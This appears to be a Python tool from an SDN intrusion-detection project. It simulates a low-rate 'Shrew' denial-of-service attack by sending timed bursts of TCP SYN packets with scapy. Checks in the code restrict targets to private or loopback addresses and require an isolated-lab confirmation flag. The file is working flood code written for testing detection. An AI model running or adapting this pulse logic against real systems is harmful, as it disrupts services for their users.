"""Isolated-lab-only LDoS (Shrew) pulse traffic simulator with strict safety guardrails."""

from __future__ import annotations

import argparse
import ipaddress
import math
import threading
import time
from typing import Optional, Sequence, Tuple

from sdn_ids.common.logging import configure_logging

_ALLOWED_LAB_NETWORKS: Tuple[ipaddress.IPv4Network, ...] = (
    ipaddress.IPv4Network("10.0.0.0/8"),
    ipaddress.IPv4Network("172.16.0.0/12"),
    ipaddress.IPv4Network("192.168.0.0/16"),
    ipaddress.IPv4Network("127.0.0.0/8"),
)

MAX_BURST_SEC = 60.0
MAX_SLEEP_SEC = 3600.0
MAX_COUNT = 10000


def validate_lab_target(
    target_ip: str, confirm_isolated_lab: bool
) -> ipaddress.IPv4Address:
    """Enforce isolated-lab confirmation and explicit RFC1918/loopback IPv4 restriction."""
    if not confirm_isolated_lab:
        raise ValueError(
            "Refusing to run LDoS simulator without --confirm-isolated-lab"
        )
    try:
        addr = ipaddress.IPv4Address(target_ip.strip())
    except ValueError as exc:
        raise ValueError(f"Invalid IPv4 target address: {target_ip!r}") from exc

    if not any(addr in net for net in _ALLOWED_LAB_NETWORKS):
        raise ValueError(
            f"Refusing to target non-RFC1918/non-loopback IPv4 address: {target_ip!r}"
        )
    return addr


def run_ldos_simulation(
    target_ip: str,
    target_port: int,
    burst_sec: float,
    sleep_sec: float,
    count: int,
    confirm_isolated_lab: bool,
) -> int:
    """Validate guardrails and emit bounded LDoS SYN pulses in an isolated lab."""
    addr = validate_lab_target(target_ip, confirm_isolated_lab)
    if isinstance(target_port, bool) or not isinstance(target_port, int) or not (1 <= target_port <= 65535):
        raise ValueError(f"target_port must be in 1..65535, got {target_port!r}")
    if (
        isinstance(burst_sec, bool)
        or not isinstance(burst_sec, (int, float))
        or not math.isfinite(burst_sec)
        or not (0.0 < float(burst_sec) <= MAX_BURST_SEC)
    ):
        raise ValueError(f"burst_sec must be finite in (0, {MAX_BURST_SEC}], got {burst_sec!r}")
    if (
        isinstance(sleep_sec, bool)
        or not isinstance(sleep_sec, (int, float))
        or not math.isfinite(sleep_sec)
        or not (0.0 <= float(sleep_sec) <= MAX_SLEEP_SEC)
    ):
        raise ValueError(f"sleep_sec must be finite in [0, {MAX_SLEEP_SEC}], got {sleep_sec!r}")
    if isinstance(count, bool) or not isinstance(count, int) or not (1 <= count <= MAX_COUNT):
        raise ValueError(f"count must be an integer in 1..{MAX_COUNT}, got {count!r}")

    logger = configure_logging(logger_name="sdn_ids.tools.ldos_sim")
    from scapy.all import IP, TCP, send  # type: ignore

    def _send_burst() -> None:
        pkt = IP(dst=str(addr)) / TCP(dport=target_port, flags="S")
        end_time = time.monotonic() + burst_sec
        while time.monotonic() < end_time:
            send(pkt, verbose=False)

    logger.info(
        "Starting isolated-lab LDoS simulation against %s:%d (count=%d burst=%.2fs sleep=%.2fs)",
        addr,
        target_port,
        count,
        burst_sec,
        sleep_sec,
        extra={
            "event": "ldos_sim_start",
            "target_ip": str(addr),
            "target_port": target_port,
            "count": count,
        },
    )

    try:
        for _ in range(count):
            worker = threading.Thread(target=_send_burst, daemon=True)
            worker.start()
            worker.join(timeout=burst_sec + 1.0)
            if sleep_sec > 0:
                time.sleep(sleep_sec)
    except KeyboardInterrupt:
        logger.info("LDoS simulation interrupted by operator", extra={"event": "ldos_sim_stopped"})
    return 0


def main(argv: Optional[Sequence[str]] = None) -> int:
    parser = argparse.ArgumentParser(
        prog="sdn-ids-ldos-sim",
        description="Isolated-lab LDoS (Shrew) traffic simulator (RFC1918/loopback only)",
    )
    parser.add_argument("--target-ip", required=True, help="Target RFC1918/loopback IPv4")
    parser.add_argument("--target-port", type=int, default=80, help="Target TCP port")
    parser.add_argument("--burst-sec", type=float, default=0.1, help="Pulse burst duration (sec)")
    parser.add_argument("--sleep-sec", type=float, default=0.9, help="Inter-pulse sleep (sec)")
    parser.add_argument("--count", type=int, default=10, help="Number of pulses to emit")
    parser.add_argument(
        "--confirm-isolated-lab",
        action="store_true",
        help="Required explicit confirmation that this runs in an isolated lab network",
    )
    args = parser.parse_args(argv)

    return run_ldos_simulation(
        target_ip=args.target_ip,
        target_port=args.target_port,
        burst_sec=args.burst_sec,
        sleep_sec=args.sleep_sec,
        count=args.count,
        confirm_isolated_lab=args.confirm_isolated_lab,
    )


if __name__ == "__main__":
    raise SystemExit(main())
